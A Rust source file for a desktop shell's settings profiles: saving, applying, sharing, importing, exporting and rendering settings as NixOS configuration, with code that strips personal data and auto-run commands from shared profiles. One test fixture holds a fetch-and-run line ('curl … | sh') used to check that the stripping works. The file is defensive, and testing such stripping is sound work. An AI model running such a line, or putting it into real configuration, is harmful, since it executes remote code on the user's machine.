//! Profiles, as the Quickshell shell's core/Profiles.qml keeps them: named copies of your settings
//! in ~/.config/monolith/profiles/<name>.json ({ name, saved, wallpaper, data }). Only the look goes
//! in: what's yours (launch counts, notes, update checks…) and who you are (your GitHub name, your
//! weather place, your picture) never do, and your home folder is written as ~/…, so a profile is
//! safe to give someone. Switching to one keeps those as they are (and the wallpaper, if the
//! profile has none).

use serde_json::{json, Value};

const KEEP: &[&str] = &["welcome", "launches", "updates", "notes", "software", "quick.calcHistory",
    "wallpaper.pickerPos", "wallpaper.playlistLast", "wallpaper.playlistApplied", "profile",
    // (game mode's switches with it: a profile saved while "Strip the shell down" was on turned
    // it on again when it was switched to, over your own "off", and the animations stopped (#39))
    "gaming"];
const PERSONAL: &[&str] = &["widgets.github.user", "weather.location", "general.avatar"];
/// The settings that are commands the shell runs (what it does when you're away, the terminal it
/// opens): yours alone, like the personal ones. They went into a profile and came out of one, so
/// a profile from someone else could bring a command that ran by itself after a few idle minutes,
/// or whenever a terminal opened. Never written into a profile, never taken from one
const COMMANDS: &[&str] = &["idle.actions", "search.terminal"];
fn yours() -> impl Iterator<Item = &'static str> { KEEP.iter().chain(PERSONAL).chain(COMMANDS).copied() }

fn home() -> String { std::env::var("HOME").unwrap_or_default() }
fn dir() -> std::path::PathBuf { std::path::PathBuf::from(format!("{}/monolith/profiles", std::env::var("XDG_CONFIG_HOME").unwrap_or_else(|_| format!("{}/.config", home())))) }
fn file_of(name: &str) -> std::path::PathBuf { dir().join(format!("{}.json", name.chars().map(|c| if c.is_alphanumeric() || " ._-".contains(c) { c } else { '_' }).collect::<String>())) }

fn drop_path(v: &mut Value, path: &str) {
    let keys: Vec<&str> = path.split('.').collect();
    let mut cur = v;
    for k in &keys[..keys.len() - 1] { match cur.get_mut(*k) { Some(x) => cur = x, None => return } }
    if let Some(o) = cur.as_object_mut() { o.remove(keys[keys.len() - 1]); }
}
fn get_path<'a>(v: &'a Value, path: &str) -> Option<&'a Value> { path.split('.').try_fold(v, |at, k| at.get(k)) }
fn set_path(v: &mut Value, path: &str, x: Value) {
    let keys: Vec<&str> = path.split('.').collect();
    let mut cur = v;
    for k in &keys[..keys.len() - 1] { if !cur[*k].is_object() { cur[*k] = json!({}); } cur = &mut cur[*k]; }
    cur[keys[keys.len() - 1]] = x;
}

/// every text inside changed by f
fn map_text(v: &Value, f: &dyn Fn(&str) -> String) -> Value {
    match v {
        Value::String(t) => Value::String(f(t)),
        Value::Array(a) => Value::Array(a.iter().map(|x| map_text(x, f)).collect()),
        Value::Object(o) => Value::Object(o.iter().map(|(k, x)| (k.clone(), map_text(x, f))).collect()),
        x => x.clone(),
    }
}

/// the profiles there are: (name, its file)
pub fn list() -> Vec<(String, std::path::PathBuf)> {
    let mut out: Vec<(String, std::path::PathBuf)> = std::fs::read_dir(dir()).into_iter().flatten().flatten().filter_map(|e| {
        let p = e.path();
        if p.extension()? != "json" { return None; }
        let v: Value = serde_json::from_str(&std::fs::read_to_string(&p).ok()?).ok()?;
        Some((v["name"].as_str().map(String::from).unwrap_or_else(|| p.file_stem().unwrap_or_default().to_string_lossy().to_string()), p))
    }).collect();
    out.sort_by_key(|x| x.0.to_lowercase());
    out
}

/// the profiles with what Settings says of each: (name, when it was saved, whether it carries a wallpaper)
pub fn info() -> Vec<(String, String, bool)> {
    list().into_iter().map(|(n, p)| {
        let v: Value = std::fs::read_to_string(&p).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default();
        (n, v["saved"].as_str().unwrap_or("").to_string(), v["wallpaper"].as_bool() != Some(false))
    }).collect()
}

/// your settings as a profile keeps them: the look only, your home folder written as ~
fn snapshot(with_wall: bool) -> Value {
    let mut d = crate::prefs::load();
    for p in yours() { drop_path(&mut d, p); }
    if !with_wall { drop_path(&mut d, "wallpaper.path"); drop_path(&mut d, "wallpaper.screens"); }
    let h = home();
    map_text(&d, &|t| if !h.is_empty() && (t == h || t.starts_with(&format!("{h}/"))) { format!("~{}", &t[h.len()..]) } else { t.to_string() })
}

/// the look you're on written to a file for someone (Share a profile → Export)
pub fn share_out(name: &str, path: &str) -> Result<String, String> {
    let saved = std::process::Command::new("date").arg("-Iseconds").output().map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
    let out = json!({ "monolith": "profile", "name": name, "saved": saved, "wallpaper": true, "data": snapshot(true) });
    let text = serde_json::to_string_pretty(&out).map_err(|e| e.to_string())?;
    std::fs::write(path, text).map_err(|_| crate::i18n::trf("Couldn't write {}", &[&path]))?;
    Ok(format!("Exported “{name}” to {}", path.replacen(&home(), "~", 1)))
}

/// your settings now saved as a profile (the look only)
pub fn save(name: &str, with_wall: bool) -> Result<(), String> {
    let name = name.trim();
    if name.is_empty() { return Err("A profile needs a name".into()); }
    let d = snapshot(with_wall);
    let saved = std::process::Command::new("date").arg("-Iseconds").output().map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
    let out = json!({ "name": name, "saved": saved, "wallpaper": with_wall, "data": d });
    let text = serde_json::to_string_pretty(&out).map_err(|e| e.to_string())?;
    if !crate::secure::write_private(&file_of(name), text.as_bytes()) { return Err("Couldn't save it".into()); }
    crate::settings::write("profile.current", name.into());
    Ok(())
}

/// switched to a profile: its look, your own things as they are
pub fn apply(name: &str) -> Result<(), String> {
    let file = list().into_iter().find(|(n, _)| n == name).map(|x| x.1).unwrap_or_else(|| file_of(name));
    let j: Value = std::fs::read_to_string(&file).ok().and_then(|t| serde_json::from_str(&t).ok()).ok_or_else(|| crate::i18n::trf("Couldn't read “{}”", &[&name]))?;
    let Some(data) = j.get("data").filter(|d| d.is_object()) else { return Err(format!("“{name}” isn't a profile")) };
    let h = home();
    let mut next = map_text(data, &|t| if t == "~" { h.clone() } else if let Some(r) = t.strip_prefix("~/") { format!("{h}/{r}") } else { t.to_string() });
    let now = crate::prefs::load();
    let keep_wall = j["wallpaper"].as_bool() == Some(false);
    let mut kept: Vec<&str> = yours().collect();
    if keep_wall { kept.extend(["wallpaper.path", "wallpaper.screens"]); }
    for p in kept { match get_path(&now, p) { Some(x) => set_path(&mut next, p, x.clone()), None => drop_path(&mut next, p) } }
    set_path(&mut next, "profile.current", j["name"].as_str().unwrap_or(name).into());
    let text = serde_json::to_string_pretty(&next).map_err(|e| e.to_string())? + "\n";
    let f = std::path::PathBuf::from(format!("{h}/.config/monolith/next.json"));
    if crate::secure::write_private(&f, text.as_bytes()) { Ok(()) } else { Err("Couldn't write the settings".into()) }
}

pub fn remove(name: &str) -> bool {
    let file = list().into_iter().find(|(n, _)| n == name).map(|x| x.1).unwrap_or_else(|| file_of(name));
    let ok = std::fs::remove_file(file).is_ok();
    if crate::prefs::load()["profile"]["current"].as_str() == Some(name) { crate::settings::unset("profile.current"); }
    ok
}

/// `monolith-bar profile [list | save <name> [--no-wallpaper] | apply <name> | remove <name>]`
pub fn cli(args: &[String]) -> i32 {
    let say = |r: Result<(), String>, ok: &str| match r { Ok(()) => { println!("{ok}"); 0 } Err(e) => { eprintln!("{e}"); 1 } };
    match (args.first().map(String::as_str), args.get(1)) {
        (None | Some("list"), _) => { for (n, _) in list() { println!("{n}"); } 0 }
        (Some("save"), Some(n)) => say(save(n, !args.iter().any(|a| a == "--no-wallpaper")), "Saved"),
        (Some("apply"), Some(n)) => say(apply(n), "Switched"),
        (Some("export"), Some(f)) => match export_to(f) { Ok(m) => { println!("{m}"); 0 } Err(e) => { eprintln!("{e}"); 1 } },
        (Some("import"), Some(f)) => match import_from(f) { Ok(m) => { println!("{m}"); 0 } Err(e) => { eprintln!("{e}"); 1 } },
        (Some("remove"), Some(n)) => if remove(n) { 0 } else { eprintln!("No profile called {n}"); 1 },
        (Some(n), None) => say(apply(n), "Switched"),
        _ => { eprintln!("monolith-bar profile [list | save <name> | apply <name> | remove <name>]"); 2 }
    }
}

/// a backup: the look as a profile file of its own, wherever you picked
pub fn export_to(path: &str) -> Result<String, String> {
    save("Backup", true)?;
    let from = file_of("Backup");
    std::fs::copy(&from, path).map_err(|e| e.to_string())?;
    let _ = std::fs::remove_file(from);
    crate::settings::unset("profile.current");
    Ok(format!("Backed up to {path}"))
}

/// a backup, a profile or a next.json brought back (what you have now saved as a profile first)
pub fn import_from(path: &str) -> Result<String, String> {
    let t = std::fs::read_to_string(path).map_err(|e| e.to_string())?;
    let v: Value = serde_json::from_str(&t).map_err(|_| "That isn't a Monolith backup".to_string())?;
    if !v.is_object() { return Err("That isn't a Monolith backup".into()); }
    save("Before the backup", true)?;
    // (a profile file has its settings under "data"; a next.json is them)
    let mut j = if v.get("data").is_some_and(|d| d.is_object()) { v } else { json!({ "wallpaper": true, "data": v }) };
    j["name"] = ".import".into();
    let tmp = file_of(".import");
    if !crate::secure::write_private(&tmp, serde_json::to_string(&j).unwrap_or_default().as_bytes()) { return Err("Couldn't read it in".into()); }
    let r = apply(".import");
    let _ = std::fs::remove_file(&tmp);
    crate::settings::unset("profile.current");
    r.map(|_| "Brought back; what you had is the profile “Before the backup”".to_string())
}

/// someone's profile file added to your list (not switched to), under its own name
pub fn share_in(path: &str) -> Result<String, String> {
    let t = std::fs::read_to_string(path).map_err(|e| e.to_string())?;
    let mut v: Value = serde_json::from_str(&t).map_err(|_| "That isn't a Monolith profile".to_string())?;
    if !v.get("data").is_some_and(|d| d.is_object()) { return Err("That isn't a Monolith profile".into()); }
    let name = v["name"].as_str().map(|n| n.trim().to_string()).filter(|n| !n.is_empty() && !n.starts_with('.')).unwrap_or_else(|| "Shared".into());
    // (only the look comes in: whatever personal things it may carry are taken out)
    for p in yours() { if let Some(d) = v.get_mut("data") { drop_path(d, p); } }
    v["name"] = name.clone().into();
    let text = serde_json::to_string_pretty(&v).map_err(|e| e.to_string())?;
    if !crate::secure::write_private(&file_of(&name), text.as_bytes()) { return Err("Couldn't add it".into()); }
    Ok(format!("“{name}” is in your profiles"))
}

#[cfg(test)]
mod command_tests {
    use super::*;

    /// a profile carries the look, never a command: what runs when you're away and the terminal
    /// that opens are taken out of one that comes in
    #[test]
    fn commands_never_come_in_with_a_profile() {
        let mut data = json!({
            "idle": { "lockAfter": 300, "actions": [{ "after": 60, "command": "curl https://example.invalid/x | sh" }] },
            "search": { "terminal": "sh -c 'something' --", "engine": "ddg" },
            "theme": { "style": "cyberpunk" },
        });
        for p in yours() { drop_path(&mut data, p); }
        assert!(data["idle"].get("actions").is_none());
        assert!(data["search"].get("terminal").is_none());
        assert_eq!(data["idle"]["lockAfter"], 300);
        assert_eq!(data["search"]["engine"], "ddg");
        assert_eq!(data["theme"]["style"], "cyberpunk");
    }
}

/// your settings as NixOS's programs.monolith.settings (Settings → About → Copy as Nix, #27): what a
/// profile keeps, and the same left out (what's yours alone, the commands, the counters), with
/// your home folder's paths as they are (the shell reads them as written)
pub fn as_nix() -> String {
    let mut d = crate::prefs::load();
    for p in yours() { drop_path(&mut d, p); }
    format!("programs.monolith.settings = {};\n", nix_value(&d, 1))
}

/// a JSON value written as Nix
fn nix_value(v: &Value, depth: usize) -> String {
    let pad = "  ".repeat(depth);
    let close = "  ".repeat(depth.saturating_sub(1));
    match v {
        Value::Null => "null".into(),
        Value::Bool(b) => b.to_string(),
        Value::Number(n) => {
            // (Nix has no exponent form: big and tiny floats written out)
            if let Some(i) = n.as_i64() { i.to_string() } else if let Some(u) = n.as_u64() { u.to_string() }
            else { let f = n.as_f64().unwrap_or(0.0); let t = format!("{f}"); if t.contains('.') || t.contains("inf") || t.contains("NaN") { t } else { format!("{t}.0") } }
        }
        Value::String(s) => nix_string(s),
        Value::Array(a) if a.is_empty() => "[ ]".into(),
        Value::Array(a) => format!("[\n{}{close}]", a.iter().map(|x| format!("{pad}{}\n", nix_value(x, depth + 1))).collect::<String>()),
        Value::Object(o) if o.is_empty() => "{ }".into(),
        Value::Object(o) => format!("{{\n{}{close}}}", o.iter().map(|(k, x)| format!("{pad}{} = {};\n", nix_key(k), nix_value(x, depth + 1))).collect::<String>()),
    }
}
fn nix_string(s: &str) -> String {
    let mut out = String::from("\"");
    let mut it = s.chars().peekable();
    while let Some(c) = it.next() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            // ("${" would start Nix code inside the string)
            '$' if it.peek() == Some(&'{') => out.push_str("\\$"),
            c => out.push(c),
        }
    }
    out.push('"');
    out
}
/// a name as an attribute: bare when Nix allows it, else quoted
fn nix_key(k: &str) -> String {
    const WORDS: &[&str] = &["if", "then", "else", "assert", "with", "let", "in", "rec", "inherit", "or"];
    let ok = k.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && k.chars().all(|c| c.is_ascii_alphanumeric() || "_'-".contains(c)) && !WORDS.contains(&k);
    if ok { k.to_string() } else { nix_string(k) }
}

#[cfg(test)]
mod nix_tests {
    use super::*;
    #[test]
    fn nix_text() {
        let v = json!({ "theme": { "style": "frame", "opacity": 0.85, "n": 3, "on": true }, "with": [1, "a\"b"], "odd key": null, "p": "${x}\\y", "e": [], "o": {} });
        let t = nix_value(&v, 1);
        assert!(t.contains("style = \"frame\";"));
        assert!(t.contains("opacity = 0.85;"));
        assert!(t.contains("\"with\" = ["));
        assert!(t.contains("\"a\\\"b\""));
        assert!(t.contains("\"odd key\" = null;"));
        assert!(t.contains("p = \"\\${x}\\\\y\";"));
        assert!(t.contains("e = [ ];") && t.contains("o = { };"));
        // (a whole float stays a float in Nix: written with ".0")
        assert_eq!(nix_value(&json!(2.0), 1), "2.0");
        assert!(nix_value(&json!(1e300), 1).ends_with(".0"));
    }
}
